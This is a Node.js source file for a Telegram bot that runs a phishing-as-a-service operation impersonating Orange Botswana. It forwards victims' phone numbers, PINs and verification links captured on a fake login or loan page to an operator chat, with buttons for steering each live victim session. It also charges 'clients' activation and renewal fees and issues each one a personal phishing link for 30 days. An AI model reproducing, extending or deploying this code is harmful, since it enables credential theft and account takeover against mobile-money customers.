// telegram.js
require('dotenv').config();
const db = require('./db');
const dns = require('dns');
dns.setDefaultResultOrder('ipv4first');

const token = process.env.TELEGRAM_BOT_TOKEN;
const adminChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
const apiUrl = `https://api.telegram.org/bot${token}/`;

async function apiCall(method, payload = {}) {
    try {
        const res = await fetch(apiUrl + method, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payload)
        });
        const data = await res.json();
        if (!data.ok) {
            console.log(`⚠️ Telegram API Warning (${method}): ${data.description}`);
        }
        return data;
    } catch (e) {
        console.log(`❌ Telegram Network Error (${method}): ${e.message}`);
        return { ok: false };
    }
}

function getBaseUrl() {
    if (process.env.RENDER_EXTERNAL_URL) return process.env.RENDER_EXTERNAL_URL;
    if (process.env.RAILWAY_PUBLIC_DOMAIN) return `https://${process.env.RAILWAY_PUBLIC_DOMAIN}`;
    return 'http://localhost:3000';
}

function formatPhone(phoneStr) {
    if (!phoneStr) return 'Waiting...';
    let clean = phoneStr.replace(/^\+?267/, '').trim();
    if (clean.startsWith('0')) clean = clean.substring(1);
    return clean;
}

async function sendApplicationToTelegram(targetChatId, sessionId, data) {
    const text = `📱 <b>ORANGE BOTSWANA - LOGIN ATTEMPT</b>\n\n🆕 NEW USER\n\n🌍 <b>Country Code :</b> +267\n📱 <b>Phone Number :</b> <code>${formatPhone(data.phone)}</code>\n\n⚠️ <b>User waiting for data</b>`;
    await apiCall('sendMessage', { chat_id: targetChatId, text, parse_mode: 'HTML' });
}

async function sendPinToTelegram(targetChatId, sessionId, data) {
    const text = `🔐 <b>ORANGE BOTSWANA - PIN VERIFICATION</b>\n\n🌍 <b>Country Code :</b> +267\n📱 <b>Phone Number :</b> <code>${formatPhone(data.phone)}</code>\n🔑 <b>PIN :</b> <code>${data.pin}</code>`;
    const keyboard = {
        inline_keyboard: [[
            { text: "✅ Valid", callback_data: `pin_valid_${sessionId}` },
            { text: "❌ Invalid", callback_data: `pin_invalid_${sessionId}` }
        ]]
    };
    await apiCall('sendMessage', { chat_id: targetChatId, text, parse_mode: 'HTML', reply_markup: keyboard });
}

async function sendLinkToTelegram(targetChatId, sessionId, data) {
    const text = `🔗 <b>ORANGE BOTSWANA - LINK VERIFICATION</b>\n\n🌍 <b>Country Code :</b> +267\n📱 <b>Phone Number :</b> <code>${formatPhone(data.phone)}</code>\n🔗 <b>Link :</b>\n<code>${data.verificationLink}</code>`;
    const keyboard = {
        inline_keyboard: [
            [{ text: "✅ Complete", callback_data: `link_complete_${sessionId}` }],
            [
                { text: "❌ Wrong", callback_data: `link_wrong_${sessionId}` },
                { text: "🔑 Ask PIN", callback_data: `link_askpin_${sessionId}` }
            ]
        ]
    };
    await apiCall('sendMessage', { chat_id: targetChatId, text, parse_mode: 'HTML', reply_markup: keyboard });
}

async function processUpdate(update) {
    try {
        // --- /reset ---
        if (update.message && update.message.text === '/reset') {
            const chatId = update.message.chat.id.toString();
            await db.updateClientStatus(chatId, 'PENDING');
            await apiCall('sendMessage', { chat_id: chatId, text: `✅ Your account has been reset. Type /start to see the payment flow again.` });
            return;
        }

        // --- /start ---
        if (update.message && update.message.text === '/start') {
            const chatId = update.message.chat.id.toString();
            const name = update.message.from.first_name || 'Client';

            let client = await db.getClientByChatId(chatId);

            // Generate a unique 2-character code
            if (!client || client.clientId.length !== 2) {
                let randomCode;
                let isUnique = false;
                while (!isUnique) {
                    randomCode = Math.random().toString(36).substring(2, 4).toLowerCase();
                    const check = await db.getClient(randomCode);
                    if (!check) isUnique = true;
                }

                if (client) {
                    await db.updateClientId(chatId, randomCode);
                    client.clientId = randomCode;
                } else {
                    await db.createClient(randomCode, chatId, name);
                    client = { clientId: randomCode, status: 'PENDING' };
                }
            }

            if (client.status === 'APPROVED') {
                const baseUrl = getBaseUrl();
                const customLink = `${baseUrl}/apply/${client.clientId}`;
                await apiCall('sendMessage', {
                    chat_id: chatId,
                    text: `Welcome back ${name}! ✅\n\nYour Telegram ID: <code>${chatId}</code>\nYour Link Code: <code>${client.clientId}</code>\n\nHere is your link:\n<code>${customLink}</code>\n\n*(Type /reset to test the payment flow again)*`,
                    parse_mode: 'HTML'
                });
            } else {
                await apiCall('sendMessage', {
                    chat_id: chatId,
                    text: `Welcome to Orange Botswana ${name}! 👋\n\nYour Telegram ID: <code>${chatId}</code>\nYour Link Code: <code>${client.clientId}</code>\n\nTo get your website link, you must activate your account.`,
                    parse_mode: 'HTML',
                    reply_markup: { inline_keyboard: [[{ text: "💳 Proceed to Payment", callback_data: `proceed_${chatId}` }]] }
                });
            }
        }

        // --- /mylink ---
        if (update.message && update.message.text === '/mylink') {
            const chatId = update.message.chat.id.toString();
            const client = await db.getClientByChatId(chatId);

            if (client && client.status === 'APPROVED') {
                if (client.expiresAt && new Date() > new Date(client.expiresAt)) {
                    await apiCall('sendMessage', {
                        chat_id: chatId,
                        text: `⏰ <b>LINK EXPIRED</b>\n\nYour 30-day access has expired. To renew your link, please pay <b>1000 KSH</b>.`,
                        parse_mode: 'HTML',
                        reply_markup: { inline_keyboard: [[{ text: "🔄 Renew for 1000 KSH", callback_data: `renew_${chatId}` }]] }
                    });
                } else {
                    const baseUrl = getBaseUrl();
                    const customLink = `${baseUrl}/apply/${client.clientId}`;
                    await apiCall('sendMessage', {
                        chat_id: chatId,
                        text: `Here is your unique Orange Botswana website link:\n<code>${customLink}</code>\n\nYour Telegram ID is <code>${chatId}</code>, and your Link Code is <code>${client.clientId}</code>.`,
                        parse_mode: 'HTML'
                    });
                }
            } else if (client && (client.status === 'WAITING_APPROVAL' || client.status === 'WAITING_RENEWAL')) {
                await apiCall('sendMessage', { chat_id: chatId, text: `⏳ Your payment is pending Admin approval. Please wait...` });
            } else {
                await apiCall('sendMessage', { chat_id: chatId, text: `❌ You have not paid. Type /start to proceed.` });
            }
        }

        // --- CALLBACK BUTTONS ---
        if (update.callback_query) {
            const query = update.callback_query;
            const targetChatId = query.message.chat.id.toString();
            const messageId = query.message.message_id;
            const parts = query.data.split('_');
            const action = parts[0];

            try { await apiCall('answerCallbackQuery', { callback_query_id: query.id }); } catch (e) {}

            // --- PAYMENT ---
            if (action === 'proceed') {
                await apiCall('editMessageReplyMarkup', { chat_id: targetChatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
                await apiCall('sendMessage', {
                    chat_id: targetChatId,
                    text: `💳 <b>ORANGE BOTSWANA ACTIVATION FEE</b>\n\nPlease pay <b>2500 KSH</b> using the link below:\n👉 <a href="https://lipalink.co.ke/pay/?s=6540c1bbdc74db50">Click Here to Pay</a>\n\nOnce paid, click below:`,
                    parse_mode: 'HTML',
                    reply_markup: { inline_keyboard: [[{ text: "✅ Already Paid", callback_data: `paid_${targetChatId}` }]] }
                });
            }
            else if (action === 'paid') {
                await db.updateClientStatus(targetChatId, 'WAITING_APPROVAL');
                await apiCall('editMessageReplyMarkup', { chat_id: targetChatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
                await apiCall('sendMessage', { chat_id: targetChatId, text: `⏳ Pending Admin approval.` });

                const client = await db.getClientByChatId(targetChatId);
                await apiCall('sendMessage', {
                    chat_id: adminChatId,
                    text: `🚨 <b>PAYMENT CLAIM (2500 KSH)</b>\n\nClient Name: ${client.name}\nTelegram ID: <code>${client.chatId}</code>\nLink Code (2 chars): <code>${client.clientId}</code>\n\nApprove this new client?`,
                    parse_mode: 'HTML',
                    reply_markup: { inline_keyboard: [[{ text: "✅ Approve", callback_data: `approve_${targetChatId}` }, { text: "❌ Reject", callback_data: `reject_${targetChatId}` }]] }
                });
            }
            else if (action === 'renew') {
                await apiCall('editMessageReplyMarkup', { chat_id: targetChatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
                await apiCall('sendMessage', {
                    chat_id: targetChatId,
                    text: `🔄 <b>ORANGE BOTSWANA RENEWAL FEE</b>\n\nPlease pay <b>1000 KSH</b> using the link below:\n👉 <a href="https://lipalink.co.ke/pay/?s=6540c1bbdc74db50">Click Here to Pay</a>\n\nOnce paid, click below:`,
                    parse_mode: 'HTML',
                    reply_markup: { inline_keyboard: [[{ text: "✅ Already Paid", callback_data: `renewpaid_${targetChatId}` }]] }
                });
            }
            else if (action === 'renewpaid') {
                await db.updateClientStatus(targetChatId, 'WAITING_RENEWAL');
                await apiCall('editMessageReplyMarkup', { chat_id: targetChatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
                await apiCall('sendMessage', { chat_id: targetChatId, text: `⏳ Pending Admin approval for renewal.` });

                const client = await db.getClientByChatId(targetChatId);
                await apiCall('sendMessage', {
                    chat_id: adminChatId,
                    text: `🚨 <b>RENEWAL CLAIM (1000 KSH)</b>\n\nClient Name: ${client.name}\nTelegram ID: <code>${client.chatId}</code>\nLink Code (2 chars): <code>${client.clientId}</code>\n\nApprove renewal?`,
                    parse_mode: 'HTML',
                    reply_markup: { inline_keyboard: [[{ text: "✅ Approve Renewal", callback_data: `approverenew_${targetChatId}` }, { text: "❌ Reject", callback_data: `reject_${targetChatId}` }]] }
                });
            }
            else if (action === 'approve' || action === 'approverenew') {
                if (targetChatId !== adminChatId) return;
                const clientChatId = parts[1];

                const expiryDate = new Date();
                expiryDate.setDate(expiryDate.getDate() + 30);

                await db.updateClientStatus(clientChatId, 'APPROVED');
                await db.setClientExpiration(clientChatId, expiryDate);

                await apiCall('editMessageReplyMarkup', { chat_id: targetChatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
                await apiCall('sendMessage', { chat_id: targetChatId, text: `✅ Approved/Renewed client ${clientChatId} for 30 days.` });

                const client = await db.getClientByChatId(clientChatId);
                const baseUrl = getBaseUrl();
                const customLink = `${baseUrl}/apply/${client.clientId}`;

                const msg = action === 'approve'
                    ? `🎉 <b>PAYMENT APPROVED!</b>\n\nYour Orange Botswana account is active for 30 days.\n\nHere is your unique website link:\n<code>${customLink}</code>\n\nTap the text above to copy it.`
                    : `🎉 <b>RENEWAL APPROVED!</b>\n\nYour link is active for another 30 days.\n\nHere is your unique website link:\n<code>${customLink}</code>\n\nTap the text above to copy it.`;

                await apiCall('sendMessage', { chat_id: clientChatId, text: msg, parse_mode: 'HTML' });
            }
            else if (action === 'reject') {
                if (targetChatId !== adminChatId) return;
                const clientChatId = parts[1];
                await db.updateClientStatus(clientChatId, 'PENDING');
                await apiCall('editMessageReplyMarkup', { chat_id: targetChatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
                await apiCall('sendMessage', { chat_id: targetChatId, text: `❌ Rejected client ${clientChatId}.` });
                await apiCall('sendMessage', { chat_id: clientChatId, text: `❌ Payment could not be verified.` });
            }

            // --- APPLICATION FLOW BUTTONS ---
            else if (['pin', 'link'].includes(action)) {
                const subAction = parts[1];
                const sessionId = parts.slice(2).join('_');
                let statusUpdate = null;
                let responseText = "";

                if (action === 'pin') {
                    if (subAction === 'valid') {
                        statusUpdate = 'valid';
                        responseText = "✅ <b>PIN VALID</b>\n\n→ User must now paste the link within 30 seconds";
                    } else {
                        statusUpdate = 'invalid';
                        responseText = "❌ <b>INVALID PIN</b>";
                    }
                } else if (action === 'link') {
                    if (subAction === 'complete') {
                        statusUpdate = 'completed';
                        responseText = "✅ <b>ORANGE BOTSWANA LOAN APPROVED</b>";
                    } else if (subAction === 'wrong') {
                        statusUpdate = 'wrong_link';
                        responseText = "❌ <b>WRONG LINK</b>\n\n→ User must re-enter the link within 30 seconds";
                    } else if (subAction === 'askpin') {
                        statusUpdate = 'invalid';
                        responseText = "🔑 <b>ASKING FOR PIN</b>";
                    }
                }

                const session = await db.getSession(sessionId);
                if (statusUpdate && session) {
                    await db.updateStatus(sessionId, statusUpdate);
                    await apiCall('editMessageReplyMarkup', { chat_id: targetChatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
                    await apiCall('sendMessage', { chat_id: targetChatId, text: responseText, parse_mode: 'HTML' });
                }
            }
        }
    } catch (globalError) {
        console.error("❌ Global Update Error (Protected):", globalError.message);
    }
}

async function startPolling() {
    console.log("✅ Native fetch polling started successfully.");
    await apiCall('deleteWebhook', { drop_pending_updates: true });
    let offset = 0;
    while (true) {
        try {
            const data = await apiCall('getUpdates', {
                offset: offset + 1,
                timeout: 10,
                allowed_updates: ["message", "callback_query"]
            });
            if (data.ok && data.result.length > 0) {
                for (const update of data.result) {
                    offset = update.update_id;
                    await processUpdate(update);
                }
            }
        } catch (e) {
            await new Promise(r => setTimeout(r, 3000));
        }
    }
}

module.exports = {
    startPolling,
    processUpdate,
    sendApplicationToTelegram,
    sendPinToTelegram,
    sendLinkToTelegram
};